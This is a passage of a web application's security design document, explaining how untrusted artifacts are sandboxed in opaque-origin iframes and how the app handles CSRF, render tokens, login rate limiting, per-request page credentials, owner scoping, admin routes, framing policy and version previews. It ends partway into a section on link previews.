# Jigsmith — Security

Companion to `architecture.md` (§4 trust boundaries, §6 render flow) and
`product_requirement_doc.md` (§6 security model). Those documents place the
boundaries; this one states the operative stance — what is enforced, by which
mechanism, and which defaults were chosen deliberately.

The one-paragraph threat model: an artifact is **untrusted code that executes in
the visitor's browser**. The server never executes it — artifact bytes are inert
data at rest, stored and served. What must be protected is therefore (a) the app's
session and API from artifact code, (b) the visitor from silent network egress,
and (c) the server itself during ingest-time fetching and optional API relay
requests. Each gets its own mechanism
below, and every hard boundary is browser- or kernel-enforced machinery, never our
own code convention.

## 1. Isolation: two origins and an opaque sandbox

- Artifacts are served only from `RENDER_ORIGIN`, never the app origin. The
  gallery embeds them as
  `<iframe src="RENDER_ORIGIN/a/:id" sandbox="allow-scripts" ...>` —
  **without `allow-same-origin`**, so the frame runs in an opaque (`null`) origin.
  Artifact code cannot read app cookies, real-origin storage, or make
  authenticated same-origin requests; two artifacts cannot read each other.
- The render surface is read-only. It looks up, wraps, and serves — it mutates
  nothing, which is what makes the same path safe to expose unauthenticated for
  share links (`/s/:shareID`).
- Every rendered document names its permitted framers in its CSP: a token-gated
  render (`/a/:id`, `/w/:id`) carries `frame-ancestors <APP_ORIGIN>`, so only
  the app's own pages may embed it, while a **share** is framable by anyone
  unless an operator restricted it with `EMBED_ORIGINS` (§1.8). Every rendered
  document also carries `Cache-Control: no-store`, so a stale document (old
  render preamble, old state, old CSP) is never served from a cache.
- The render preamble's write path is the only channel out of the sandbox: a
  `postMessage` with `targetOrigin` pinned to the app origin. The host page
  accepts a state message only after checking its shape **and** that
  `e.source` is the artifact iframe's own window (the sandboxed frame's
  `e.origin` is `"null"`, so identity is established by source window, not origin
  string). Only then does the host — same-origin with the API and authenticated —
  perform the `PUT /api/artifacts/:id/state`. The artifact itself never holds a
  credential and never reaches the API.

Direct opens from the artifact viewer first show an app-origin confirmation
(Exh-2ppi), shared by the controls menu, capability banner, and device/location
approval flows. “Do not ask again for this artifact” is saved only after
“Open directly” succeeds, in this browser's app-origin storage keyed by viewer
and artifact. Read-only recipients can remember their own choice; storage
failure leaves the confirmation enabled. This preference grants no artifact
capability. Frame reloads still use the fresh-token `/open` redirect without
confirmation, and external destination approvals follow their existing flow.

### 1.1 Module workers: an accepted opaque-origin limitation

The opaque origin has one benign casualty. Chrome refuses to fetch a **module**
worker's script for an opaque origin, so a `Worker(url, { type: 'module' })`
constructed inside the sandbox fires `onerror` with an empty message and never
runs — with **no** `securitypolicyviolation`, so it is not a CSP fault and cannot
be relaxed with CSP. Classic `blob:`/`data:` workers run fine in the same frame
(av-x01o); only module workers trip this. The same module worker runs fine when
the artifact is opened **top-level** at `RENDER_ORIGIN/a/:id`, which has a real
origin. Practical impact: ffmpeg.wasm 0.12 always spawns its class worker as
`{ type: 'module' }`, so it transcodes correctly in a new tab or share link but
hangs on "Loading…" in the gallery's embedded preview.

**Stance (av-yvtb): keep the opaque sandbox, detect and warn.** We deliberately
do **not** fix this by giving the frame a real origin (per-artifact subdomains +
`allow-same-origin`). The opaque origin does double duty — it is the trust
boundary *and* the enforcement of "all state is server state": in a
no-`allow-same-origin` frame the real `localStorage` throws, so the storage shim
is the only possible store and cross-device is airtight. A real origin would hand
the artifact a disk-backed store for any surface the shim doesn't cover (e.g.
IndexedDB, still deferred), landing state per-device again. So a real origin
stays an explicit **hardened opt-in**, never the default (spec §12).

Instead the render preamble wraps the `Worker` constructor (framed-only, under
the same `window.parent !== window` guard as the other bridges): when it sees
`{ type: 'module' }` while `self.origin === 'null'` (the effective, opaque
origin — `location.origin` still reports the URL's tuple origin here, so it is
the wrong signal), it `postMessage`s a diagnostic to the host frame (pinned to
the app origin, first occurrence only), then constructs the real worker
unchanged — runtime behavior is not altered; the worker fails on its own as
before. The diagnostic is deliberately **capability-agnostic**: a generic
`__avCapabilityWarning` message naming the capability (`module-worker` in phase 1)
plus an optional resource string, so future detections reuse the same channel and
banner rather than adding message types. The gallery detail page listens for it
and reveals a non-blocking banner: a generic, reusable headline for a
non-technical audience ("This artifact uses unsupported browser capabilities.
Open it directly to run it.") over a default-collapsed `<details>` whose copy is
selected from the reported capability — the specific failure and, when known, its
resource (the worker script URL) — with a generic fallback for any
not-yet-described capability. It offers "Open in new tab" (the top-level render,
which runs it). This converts a silent, indefinite hang into an explained,
actionable state.
`SharedWorker` and service-worker registration fail on an opaque origin too and
are a possible follow-on; phase 1 covers module `Worker`s only, and a new
detection needs only a capability slug plus a copy entry, not a new message or
banner. An agent-assisted rewrite to a sandbox-compatible worker is tracked as
phase 2 of av-yvtb.

### 1.2 Web Storage in an opaque origin

Storage is keyed by origin, and an opaque origin cannot produce a key — so the
sandboxed frame gets no storage area at all. `localStorage`, `sessionStorage`,
and `indexedDB` each throw a `SecurityError` on **property access**, before any
method call, which kills an artifact that reads storage at the top of its
script. The render preamble must therefore install *something* under both Web
Storage names; the only question is what backs each one.

- **`localStorage` → the server.** State is inlined at render and writes bridge
  through the host frame (§1). This is the cross-device store, and the opaque
  origin is what makes it airtight: there is no real per-device store to fall
  back to.
- **`sessionStorage` → a separate, purely in-memory namespace.** Its own cache,
  no write-through, no `artifact_state` rows, nothing leaving the frame. The two
  namespaces are distinct objects over distinct caches, so a key written to one
  is not readable from the other — what the standard requires and what artifacts
  are written against. Because it produces no rows, giving state a principal
  (av-q0ub) left `sessionStorage` untouched: there is nothing stored to scope,
  and a frame-local, per-navigation namespace already belongs to exactly one
  viewer on exactly one device.

In-memory is not a degradation of `sessionStorage` here, it is its native
behavior: a sandboxed browsing context is assigned a **fresh opaque origin on
every navigation**, so native `sessionStorage` would also start empty after each
(re)load, and each frame's origin is unique, so two frames sharing one would be
the wrong behavior. Keeping it out of the server is also the conservative
choice: `sessionStorage` is where artifacts put what should *not* survive, so
persisting it would both invert the lifetime the author chose and turn
throwaway values into durable, cross-device rows.

The `sessionStorage` replacement is **framed-only**, under the same
`window.parent !== window` guard as the capability bridges. Opened top-level at
`RENDER_ORIGIN/a/:id` the document has a real origin where native
`sessionStorage` works, is tab-scoped, and survives a reload — replacing it
there would be a strict downgrade. `localStorage` installs unconditionally,
since it also serves the inlined reads top-level.

`IndexedDB` is not intercepted (deferred). Note it does not quietly fall back
to per-device storage in the frame either — like the others, it throws.

### 1.3 The render origin is sessionless: signed render tokens

Keep `RENDER_ORIGIN` free of app sessions and cookies. A top-level
artifact runs outside the iframe sandbox and can read its own URL.
Set `Referrer-Policy: no-referrer` on every render response, including
errors, to avoid sending credentials with subresource requests.

[Render tokens](../internal/rendertoken/rendertoken.go) in query parameter
`t` last ten minutes and bind to one owner and artifact. Version previews
use a separate scope for each sequence (§1.9). Mint frame tokens while
rendering the app page. Link to app-origin `/artifacts/:id/open` so the
redirect mints a fresh token on click.

- Verify HMAC-SHA256 over the format version, document scope and encoded
  claims before parsing. Derive a dedicated key from the server secret,
  separate from provider-key encryption. An ephemeral fallback invalidates
  tokens on restart. Missing signer, invalid or expired tokens and owner
  mismatches all return 404.
- Require owner `o` and expiry `e`. Reject unknown, duplicate or malformed
  claims. Reserve `s` for share IDs. The signed anonymous flag `a` forbids
  viewer `p` and disables state reads and persistence for public-library
  visitors.
- Otherwise `p` identifies the viewer, defaulting to the owner. Recipients
  retain their own viewer ID in both [sharing modes](architecture.md#7-sharing).
  Resolve the current mode through `Artifact.StatePrincipal` at render time,
  just like the [state API](api.md#state-cross-device-sync).

[Public links](api.md#shares) need no token. Only a live share ID authorizes
the read-only view with owner state. Artifact IDs are visible in documents
and grant no public access. Replacing a link invalidates its URL even for
named recipients, whose separate grants remain valid.

### 1.4 The app origin's session: `SameSite=Lax` is the CSRF control

The session cookie (av-30rj) is an **ambient** credential: the browser attaches
it to every request the app origin receives, including ones another site caused.
The bearer token it joined has no such exposure — an attacker's page cannot set
an `Authorization` header — so cookie auth is what introduced cross-site request
forgery as a question here at all. It is answered by one cookie attribute rather
than by a token layer.

**`SameSite=Lax`, set explicitly** (`internal/api/auth.go`). That is sufficient,
for two reasons which both have to hold:

1. Lax **withholds the cookie on cross-site unsafe methods**. A forged
   `POST`/`PUT`/`PATCH`/`DELETE` from another origin arrives with no credential
   and is answered `401`. Setting the attribute explicitly matters on its own:
   Chrome's "Lax+POST" two-minute grace applies only to cookies carrying *no*
   `SameSite` attribute, so the browser default is weaker than the value.
2. Lax **does send the cookie on a cross-site top-level GET** — which is safe
   only because **no GET route mutates**. Every `r.Get` in the API group is a
   read: list, detail, state, widget, transcripts, agent key, collections, tags.

The property is "every GET is a *read*", deliberately not "every GET is
*authenticated*". A public instance (av-4ac9) serves some of those reads with no
credential at all, and an unauthenticated GET has no credential to abuse — so
opening a route up does not weaken this, while making one mutate does.

Both conditions are pinned by `internal/api/csrf_test.go`: the attribute
directly, and the no-mutating-GET rule by walking the app mux with `chi.Walk` and
requiring every registered GET route to be declared a read in an exact-match
list. A newly added GET route fails the suite until someone classifies it.

Two consequences worth stating, so neither is rediscovered as a compatibility
problem:

- **Changing `SameSite` is a security change, not a config tweak.** `None` — the
  value an embed or a cross-origin browser client would ask for — hands every
  mutating route to any page the user visits. There is no CSRF token underneath
  to catch it.
- **Adding a mutating GET is a security change too.** A
  `GET /api/artifacts/:id/refetch` convenience route is exactly the shape that
  would look harmless; it would be forgeable with an `<img>` tag. Mutations stay
  on unsafe methods.

**No CSRF tokens.** A token layer would be redundant machinery over a protection
the browser already applies, on an API whose other credential cannot be forged at
all. The cost of that choice is that the protection is one attribute deep — which
is precisely why it is written down here and pinned by tests rather than left to
be inferred from the code.

The login flow holds the only GET routes that do change state, and each is safe
for its own reason rather than by the rule above:

- `GET /auth/login` mints short-lived state/verifier cookies before any session
  exists. Forging it starts a login the attacker cannot finish. (On an instance
  with a local credential it renders the login page and mints no login state; it is
  declared by its worse case.)
- `GET /auth/login` also sets `jigsmith_descent_seen=1` the first time, to play
  the sign-in animation once (Exh-vsw0). It is not a credential or an identifier:
  a constant, host-only, `HttpOnly`, `SameSite=Lax`, `Secure` with `APP_ORIGIN`,
  cleared at sign-out; forging, stealing or deleting it changes only whether a
  background image moves. It is never set on the render origin.
- `GET /auth/sso` is that provider redirect split out, so the login page has
  something to point its SSO button at when both login paths exist. Same
  cookies, same reason.
- `GET /auth/callback` **is** a cross-site top-level GET by construction — the
  provider redirects the browser to it — and carries its own forgery defence:
  the `state` it must match was parked in a cookie by this origin.
- `GET /auth/logout` revokes a session. A forged request achieves nothing worse
  than logging the user out, and logout stays a link because that is the
  affordance people expect. In hosted mode it is the page that signs out of
  Clerk, and Clerk's own sign-out lands on it too (`afterSignOutUrl`,
  Exh-vsw0); a forged one still only signs the user out and re-arms the
  descent. `GET /auth/signup` (hosted only) sets the same descent marker as
  `/auth/login` and nothing else. `TestNoAppOriginGETRouteMutates` walks the
  hosted configuration too, so these routes are declared, and
  `TestHostedDescentCookieOnlyTouchesTheMarker` pins what they write.

`POST /auth/local` — the local credential's login (av-q30x) — is on an unsafe
method and so is covered by condition 1 like any other mutation. It is worth
stating that it needs nothing further: Lax protects requests that *carry* an
ambient credential, and this one runs before any session exists, so the only
thing a cross-site page could forge is a login it must already know the password
to complete. Its post-login destination arrives in a form field rather than a
query parameter, so it goes through the same `safeNext` and can still only be a
path on this origin.

**Guessing, as opposed to forging, is throttled** (av-t21v,
`internal/api/loginratelimit.go`). bcrypt's cost used to be the whole of that
answer — a guess costs the attacker the same tens of milliseconds it costs the
server — and it was a fair one while an instance had exactly one credential.
Issuing credentials for several people (av-sz4e) does not scale that attack, it
changes its shape: credential stuffing sprays one likely password across N
accounts, so a per-guess cost premised on thousands of guesses at one account
buys almost nothing. The endpoint is now rate-limited in process, as middleware
on the route rather than a check inside the handler, so that what a credential
*is* remains the handler's question and how often it may be asked is not.

Two token buckets, both of which must allow an attempt:

| Key | Budget | Why it is not enough alone |
|---|---|---|
| Source address | 20 failures at once, then one back every 3 s | Shared by a household behind one NAT — and, behind the operator's reverse proxy, potentially by everyone — so it is the generous one; and a botnet rotates past it |
| Username, case-folded | 10 failures at once, then one back every 30 s | Survives a botnet, since rotating addresses does not rotate the account being guessed — but the collateral lands on one named person |

The address is read from the peer, which a client cannot forge. `X-Forwarded-For`
is consulted only when the peer is itself loopback or private — plausibly the
operator's own proxy — and only its rightmost entry, the hop that proxy
appended; the leftmost entries are whatever the client sent and are exactly what
an attacker would spoof for a fresh budget per request.

Four properties are deliberate, and each is pinned by a test:

- **Only failures are debited, and the check runs before the handler.** A
  correct sign-in costs nothing and is never delayed by unrelated traffic's
  failures. Signing in also returns that *username's* budget, so two typos are
  not still held against the account tomorrow; the source's budget is not
  refunded, or anyone holding one valid credential could top it up between
  guesses at somebody else's.
- **Nothing is disabled.** An emptied bucket refills on a clock, so the worst an
  attacker can impose on a real user is a wait of one refill interval, with
  nothing for an operator to un-lock. A failed-attempt counter that disabled an
  identity would hand every attacker a denial of service against any name they
  could guess — the throttle exists to slow attempts, never to disable a person.
- **There is no instance-wide budget.** It would be the one key a single source
  could use to shut the front door on everybody, which is a worse failure than
  the brute force it would slow.
- **Memory is bounded.** Both keys are attacker-controlled, so a map that only
  grows is itself the denial of service. Each limiter holds at most 2×4096 live
  keys (two generations, the older dropped whole on rotation), a lookup never
  creates an entry — only a failure does — and a bucket refilled to full is
  deleted rather than kept, so an honest instance's map is empty rather than
  merely bounded.

Nothing is persisted, deliberately: attempt counters do not earn a table. A
restart forfeits at most a few minutes of budget, and an attacker able to
restart the process has already won something larger.

**The proxy still matters, now as the complement rather than the answer.** An
in-process limiter is blindest to the case it is worst against — a distributed
spray, many addresses and many accounts, one guess each — and it cannot refuse a
request before the process has paid to read it. An instance on the open internet
should keep a connection-rate or fail2ban policy at its ingress, where the rest
of that deployment's ingress policy already lives. What has changed is that this
is no longer the only thing between a stolen password list and the library.

### 1.5 What credential a page embeds: derived from the request

The server-rendered pages are HTML. They sit outside the API's auth group, and
their own JavaScript authenticates the calls they make — so every page render
has to decide what credential to write into its bootstrap `<script>`. For as
long as every page visitor *was* the operator, the answer was the process's
`AUTH_TOKEN` and that was correct.

Sessions (§1.4) and public mode ended that, and left a real defect behind
(av-5imk). A logged-in user loaded a page and was handed the operator's
full-authority service credential. Logging out deleted the session row — but not
the token in page source they had already loaded. That token grants write
authority over every artifact, every collection, the share table and the BYO
provider key; it is not per-user, so it cannot be revoked for one person; it can
only be rotated for everyone. **Logout did not revoke API access**, which is the
one property opaque server-side sessions were chosen to provide.

The credential is therefore derived from the **request**, in one place
(`internal/api/pagecredential.go`), and nowhere else reads `cfg.AuthToken` for
this purpose. Three cases:

| Visitor | `TOKEN` | `READ_ONLY` | Why |
|---|---|---|---|
| Session-authenticated browser | *empty* | `false` | The cookie is already a per-user, server-side-revocable credential, and the browser attaches it to every same-origin fetch. `authMiddleware` checks the session before anything else, so the page's calls authenticate on it alone. An embedded bearer token would be a second, stronger credential that logout cannot take back. |
| Anonymous visitor on a public instance | *empty* | `true` | There is no credential to give someone who presented none. The page refuses writes locally rather than sending them to be refused, so it degrades to read-only instead of erroring. |
| No identity provider configured | the static token | `false` | A single-user instance issues no sessions, so the static token is the only credential its page JS can authenticate with — and its page visitor is by construction the operator who already holds it. Nothing changes for the self-hoster. |

The third case is written as "no identity provider", deliberately not "no
session". On an instance that *has* a provider, a page render that resolved no
session is either a public visitor or a gap in `sessionGate`, and the service
token is the right answer to neither. Falling back to it would turn every future
hole in the gate into a credential leak rather than a `401`.

`READ_ONLY` is its own column and not `TOKEN == ""` because the two answer
different questions, and av-awr4 is the case that makes the difference load
bearing: a **recipient** of a shared artifact is a session-authenticated
browser holding a real credential, read-only about *this* artifact and not
about their own library. The detail page therefore narrows the resolved value
per artifact (`pageCredentials.forArtifactOwnedBy`), only ever removing
authority, and the resulting flag decides both what the page renders and what
`apiFetch` will send — one decision, so a control cannot outlive the credential
that would have to back it. Ownership cannot live on the Principal itself: a
Principal is resolved before any artifact is named, and read-only-everywhere
would lock a recipient out of their own shelf.

Two supporting pieces follow from the same decision:

- **One client spends it.** `web/gallery/api.js` exposes `apiFetch`; no page
  script builds an `Authorization` header. The three cases are distinguished
  once, so a call site cannot get them individually wrong.
- **The SSE stream is the exception that proves it.** `EventSource` sets no
  headers, so a token has to travel in the query string — `apiEventSource`
  appends it only when the page was given one, and a session-authenticated
  stream carries the cookie instead and no token in a URL at all. The stream
  route accepts both (`authorizeEventStream`). Narrowing the query-string
  credential itself is av-rgp1.

Pinned by `internal/api/pagecredential_test.go`, which walks the app mux with
`chi.Walk`, requires an exact-match row for every registered GET route, requests
each one as a session-authenticated visitor, and asserts no response body
contains the token. As with §1.4's walk, a newly added page route fails the suite
until someone declares it — because the failure this prevents is silent: the page
works perfectly while it leaks.

### 1.6 Whose library a page renders: the session's owner, on every page route

§1.5 is about the credential a page *hands its scripts*. This is the adjacent
question the same request has to answer: **whose data the page renders
server-side.** The two are complementary, not alternatives — one decides what
the page may do, the other what it may show — and the second is the more serious
to get wrong, because a wrong library is served without anyone having to spend a
credential at all.

`owner_id` became a real query predicate on every API read in av-ep8k. The page
routes did not get it (av-syug). They are registered outside the API's auth
group, so they never ran `ownerMiddleware`; `sessionGate` resolved the visitor's
user and propagated only the *boolean* §1.5 needed; and `ownerIDFromCtx` quietly
answered `defaultOwnerID` for a request nobody had attributed. A user whose
`owner_id` was 2 logged in, loaded `/`, and was served **owner 1's library** —
and because `renderURLs` takes its principal from the same helper, that page's
frame tokens named owner 1 too, so the render surface's `a.OwnerID == principal`
check (§1.3) passed and owner 1's artifacts rendered inside user 2's gallery,
bodies and inlined state included. Not exploitable while every owner was 1; live
the instant a second user existed.

The owner now reaches a page request the way the credential does — from the
request, through middleware, in one place:

| Where | Who resolves the owner | To what |
|---|---|---|
| API group (`/api/*`) | `authMiddleware` | the session's user, the agent grant's `OwnerID`, or `PUBLIC_OWNER_ID` for a public visitor; `ownerMiddleware` supplies the single-user default for a token-authenticated client |
| Page group (`/`, `/new`, `/artifacts/…`, `/agent`, `/admin/users`, `/settings`, `/profile`, `/partials/*`) | `sessionGate` | the session's user — the same `sessionUser` lookup it already performed for §1.5, no longer discarded |
| Page group, instance with no login | `ownerMiddleware` | the single-user default |

`ownerMiddleware` never overwrites an owner resolved upstream, which is what
lets it sit under both credential paths with no ordering rule to remember.
Membership of the page group in `setupRoutes` is the declaration that a route is
owner-scoped; a page route registered outside it gets no owner at all.

**`ownerIDFromCtx` fails closed.** A request nobody attributed resolves to
`noOwner` (0), which matches no row — owner ids start at 1 — so a scoped read
made with it returns the empty set. That mirrors the choice the store layer had
already made (`ListArtifacts` treats an unset `OwnerID` as matching nothing) and
corrects the asymmetry that made this bug invisible: a plausible default
produced no error, no zero value and no failing test, just the wrong shelf. It
is affordable because nothing depends on the guess any more — every route that
reads library data resolves an owner explicitly, so an unattributed request is a
wiring defect rather than a deployment shape. The two failure modes are not
comparable: an empty library is a visible bug its own operator reports, while
the wrong library is an invisible cross-tenant read its victim never learns
about. (Returning `(int64, bool)` would make the omission a compile error, but
at ~40 call sites answering it identically it buys a mechanical `if !ok` that is
copied rather than thought about; the enforcement that actually catches a new
unscoped page is the route walk below.)

Pinned by `internal/api/pageowner_test.go`, which walks the app mux like §1.4
and §1.5 and requires an explicit row per registered GET route — either
`ownerScoped`, or a stated reason it is not. Owner-scoped rows are then
exercised against **two real owners**: as owner 2, each route must render owner
2's own artifact (the non-vacuity control), must show no trace of owner 1's
title, source or stored state, and every render URL it emits must carry a token
that verifies to owner 2. Those URLs are then *followed to the render origin*,
because the leak being prevented is content and state, not filenames. The same
rows are walked again on a single-user instance, where `sessionGate` is a
pass-through and the owner can only come from the page group — which is what
makes group membership enforced rather than conventional.

### 1.7 Whether a request may act on *another* account: `adminOnly`

§1.6 answers "whose library" and stops there, which is the right answer for
every route that reads a library. Administration (av-utap) is the one surface
where it is not enough: creating an account, resetting somebody's password and
disabling somebody's login are not reads of a library at all, so no amount of
owner scoping constrains them. They need a *third* property, and it is the one
none of the three route walks above tests.

**A session is not authorization here.** That is the whole boundary. A person
acting on their own account needs nothing more than a session (av-g2dx, now
`/profile` — av-qo05); an admin acting on the instance needs strictly more, and
the two surfaces share page furniture. So the check lives on the route —
`adminOnly` (`internal/api/admin.go`) wraps the page and the whole
`/api/admin/*` group, and
no admin route shares a handler with a non-admin one. Getting this wrong in the
obvious way, by hanging an admin control off a settings page guarded only by
being logged in, lets any account reset the admin's password.

**The most destructive route on the instance is not one of them.** `DELETE
/api/account` (av-4wyq) erases an account and the library it owns, and a plain
session is the whole of its authorization — because it takes **no id**, from the
path or the body, and can therefore only ever reach the account the session
already resolved to. That is the same argument `/profile` makes, applied to a
mutation: a route that cannot name a target needs no check that the target is
yours. It is registered outside the `/api/admin/*` group deliberately, so the
distinction is visible where the routes are, and it requires a *session*
specifically — the service token is not a person, and would resolve to the
single-user default owner's library. Its confirmation phrase is re-checked
server-side, but that is interlock rather than authorization: it guards against
a mis-tap, not against a caller who should not be here.

- **It refuses with `404`, before looking at the target.** To a non-admin the
  surface does not exist, and "you may not touch user 7" is byte-identical to
  "there is no user 7" — an admin acting on a missing id gets the same 404 — so
  a refusal cannot be used to enumerate the directory.
- **Never an agent grant, never an anonymous public visitor.** Both are checked
  first so no later branch can widen them. The service token *is* admin (it
  already holds full authority over every API route); a session is admin only
  while the account behind it is an enabled admin, re-read per request so a
  demotion lands on the next one.
- **Disabling revokes, it does not merely refuse.** `Store.SetUserDisabled`
  deletes that user's `sessions` rows in the same transaction that sets the
  column, so the sessions §1.4 made server-side rows are gone rather than
  merely unrenewable. Login is then refused on every path, the `LOGIN_USERNAME`
  break-glass pair included.
- **The last enabled admin cannot be demoted or disabled**, guarded inside the
  `UPDATE` rather than by a read beforehand, so nothing can slip between the
  check and the write.

Pinned by `internal/api/admin_test.go`, which drives every admin route with a
real non-admin's real session and asserts the refusal is identical for an
account that exists and one that does not, then uses a live cookie *after* a
disable to prove the session really ended.

### 1.8 Who may frame a render document: `frame-ancestors`, and what it is worth

Every rendered document names its permitted framers, and the answer depends on
which document it is:

| Route | `frame-ancestors` |
|-------|-------------------|
| `/a/:id`, `/w/:id`, `/a/:id/versions/:seq` | `<APP_ORIGIN>` — always, whatever is configured |
| `/s/:shareID`, `EMBED_ORIGINS` unset | `*` — any site may frame it |
| `/s/:shareID`, `EMBED_ORIGINS` set | `<APP_ORIGIN> <the configured origins>` |

So `EMBED_ORIGINS` (av-6nbo, inverted by av-q3iy) is a **lockdown**: setting it
takes framing away from everyone it does not name. It is the only configuration
on this surface whose presence narrows rather than widens, and it is worth
saying so plainly because the name reads the other way.

**A share is open because a share is a public link.** Its content is readable by
anyone holding the URL — that is the entire point of minting one — so a header
refusing to let that URL be embedded contradicts what it is for, while costing
every operator who wants their own site to show their own artifact a lookup
first. Denying by default would have been configuration for its own sake.

**Shares only, in both directions.** `/s/:shareID` carries no render token and
therefore no principal: it is authorized by the share row, is already readable
by anyone holding the link, and is the one render document whose purpose is to
be seen somewhere other than the gallery. `/a/:id` and `/w/:id` are the
opposite — reached with a token naming a viewer (§1.3) and rendered with *that
viewer's* state inlined — so they are framed by the app alone whatever is
configured: neither opened by the default nor narrowed by a setting. The
decision is made at the routes rather than inside the CSP builder, which holds
no policy about framing; `internal/render/embed_test.go` asserts every cell of
the table above.

**And this header is the second lock, not the first** — which is what makes the
open default cheap. It is worth being precise about what it defends, because it
is easy to credit it with more:

- Gallery state/capability preamble messages target `APP_ORIGIN`, never `'*'`.
  Attributed public shares have a separate URL-only message to their own opaque
  wrapper (see Optional anonymous-share attribution below), never the embedding host.
  A page on another origin therefore receives no state/capability messages
  however it framed the document — and in the same stroke a share embedded elsewhere
  cannot *save* state, because its write-through is addressed to a parent that
  is not the framer. State on such a page is read-at-render and dies with the
  frame.
- No cookie is ever set on the render origin (§1.3), so there is no session for
  a hostile framer to clickjack.
- A share render holds no privileged control — no share-management UI, no
  approval prompt, no account surface — so there is no click for a framing page
  to steal the meaning of.

What a framing site gets, then, is a page it could already have linked to, in a
box on its own page. What it does not get is the shim's messages, a session, or
a control worth stealing a click into. An operator who still wants framing
closed — a corporate deployment where a share is internal-only, say — has
`EMBED_ORIGINS` for it, and setting it to their own app origin refuses everyone
else.

### 1.9 Looking at an earlier version: history has its own credential, and nothing persists (av-vw7r)

`GET RENDER_ORIGIN/a/:id/versions/:seq` serves one earlier version of an artifact:
its body as it was, running, beside the data that version left behind. It exists so
a person can see what a rollback or a restore would give them before choosing it
(`product_requirement_doc.md` §8.5), from the History card in the chat and from the
edit page's Versions panel.

It needs its own treatment because of what it can reach. A version is not the
artifact as it is: it is code the owner has since rewritten and data the owner has
since cleared. The live document never shows either, so nothing that reasoned about
the live document — the token's scope, the state it inlines — covers this one.
Three decisions follow, each with a test that fails without it.

**History has its own credential.** A render token is an HMAC that mixes in the name
of the document it is for (§1.3 — an artifact id, until now). For a version that name
is `rendertoken.VersionScope(id, seq)`, so a token minted for the live document does
not verify on a version's route, a version's token does not verify on the live
document, and a token for one version does not open another. This is the point of
it: the artifact can read its own live token out of `location.href`, and under §1.3
that grants it only what it already has. History is more than it already has, so the
token it can read must not be able to ask for it — otherwise an artifact with a
network allowlist could hand its token to an origin that then fetched the owner's
old data. It costs no claim and no wire change; the scoping is the signature, as it
is for the artifact id. Version tokens are minted only for the owner (a grant does
not carry history, and the fragment that mints them is owner-scoped), and the render
surface refuses one that names anybody else or nobody, so a future minting call site
cannot widen it. Every refusal is the same `404` a bad token gets, the current
version included.

**Nothing it does persists, for three independent reasons.** The anonymous render
(§1.3) already has a shim that does not write, and its argument for putting that in
the preamble ends "the API's auth remains the enforcement". That argument does not
hold here, and this is the difference worth stating: the page that frames a version
is the *owner's own*, authenticated as the owner, so a write that reached it would be
performed. Nothing about the document's principal would refuse it. So:

1. **The shim does not write** — `VERSION_VIEW` stops `persistState` and refuses a
   resync, because a snapshot is how the data *was* and a resync is the host posting
   in how it *is*. Honest: the document does not claim to save, and it says so when
   it declines to (below).
2. **The bridges check the live frame's window.** Modify keeps the live artifact
   frame mounted while the version viewer opens a separate iframe in its dialog.
   The artifact page accepts state writes from the live iframe's
   `contentWindow`. The version frame has its own window, so its state messages
   are ignored. The edit page has no artifact state bridge.
3. **The document has no real origin, however it is loaded.** The response carries a
   CSP `sandbox allow-scripts allow-forms` of its own. The frame is sandboxed too,
   but a version URL opened top-level would otherwise be a real-origin document on
   the render origin, with IndexedDB, cookies and the Cache API shared with every
   other artifact there — places an old version could keep data that no restore
   would ever undo. With the directive it gets an opaque origin and those throw.

**It says so when it refuses (the one message the host does listen for).** A tool that
saves quietly looks exactly like one that has, so the shim does not drop a write in
silence: the first write it refuses — `persistState` reaching the version branch, the
same condition under which the live shim would have posted `__avState`, so "a change
that would have been saved" has one definition — is reported to the host as
`__avVersionUnsaved`, once per load, and the host reveals a banner that is already in
the page. It is drawn as the capability warning is (§1.1 — the same `.banner-warn`, the
same collapsed Details), in the page's own chrome and never in the artifact's DOM,
which the artifact could forge, and it says that nothing is saved until the version is
the active one. The edit page offers **Restore** and Modify History offers
**Restore vN and continue**. A restore puts back the version's saved data.
Changes made during preview are discarded.

That is a deliberate hole in "the host does not hear it", and what makes it safe to
make is how little the hole carries:

- **The message holds nothing.** No op, no key, no value — the artifact's code chooses
  all three, and the host needs to know only that a write was refused, never what it
  was. It is pinned to the app origin like every message the frame sends, and sent once
  (a tool that autosaves would otherwise post on every tick).
- **The listener is not a bridge.** It lives in `components.js`, apart from every bridge
  that serves the artifact frame, identifies the viewer's own frame by *source window*
  (a sandboxed frame's origin is the string `"null"` and proves nothing), and has one
  effect: un-hiding a fixed sentence. Nothing in the message chooses what is revealed,
  where, or what is written, so a notice the artifact forges is no worse than the
  notice appearing.
- **The notice only changes the banner.** State writes still require the
  live frame's source window. The version response's CSP sandbox keeps it on
  an opaque origin.

It fires on the first write the view refuses *whoever caused it*: a tool that writes
defaults at startup raises the notice as the view opens. That is accurate — it tried to
save and could not — and distinguishing a person's change from a tool's own would take a
guess about intent this product does not otherwise make.

Verified end to end in a browser rather than argued: in a version view the artifact
counts (it works inside its frame), live data is unchanged, no write request leaves
the page, viewing it again shows the original snapshot, and a hand-forged state
message does nothing — while the *same* message from the artifact frame is persisted
(so the version frame is protected by what it is, not by the test), and the live
document opened top-level has a real origin and IndexedDB where the version has
neither. The first change that would have been saved raises the notice on both pages
(hidden until then, one notice however many changes, gone with the viewer), a notice
that did not come from the version frame does nothing, and restoring afterwards puts
back exactly what the version left rather than what was clicked in the preview.

What it deliberately is not. It is the artifact running, so it can use the network
its allowlist permits — the allowlist is the artifact's current one, which is not
versioned — and an old version holding a snapshot is therefore exposed exactly as the
live artifact is, to origins the owner already approved. It is denied camera,
microphone and geolocation whatever the artifact's approvals say (a camera approval is a decision about the
artifact as it is now, and a preview is not the place a device is first reached), and
it is framed by the app origin alone. Its bridges are present in the document but
nothing hosts them for it, so downloads, clipboard and links do nothing in a preview
rather than raising prompts that would write per-artifact authority. Location calls
are denied asynchronously within the preview itself: no host request is sent, and
the error callback receives `PERMISSION_DENIED` instead of waiting for a reply that
will never come. `clearWatch` still cancels a pending callback.

Pinned by `internal/render/version_test.go` (what is served, the scope matrix, the
owner-only line, the headers), `internal/rendertoken` (the scope), the shim harness
in `web/gallery/render.shim.test.mjs` (run, not read — including that the notice is
sent once, empty, to the app origin, and by a version view alone),
`web/gallery/components.versionviewer.test.mjs` (the listener: only the viewer's own
frame, only the notice's own shape, one fixed effect), and
`internal/api/versionviewer_test.go`, whose last cases ask the *real* render handler
for the URL the app minted.

### 1.10 Link previews: what a share says about itself, and the one browser on our side (av-rclm)

A chat app unfurling a pasted `/s/:shareID` is a stranger with no credential,
which is exactly who the share route already serves. So the preview follows
the share route's rule and adds nothing to it. A live anonymous link carries
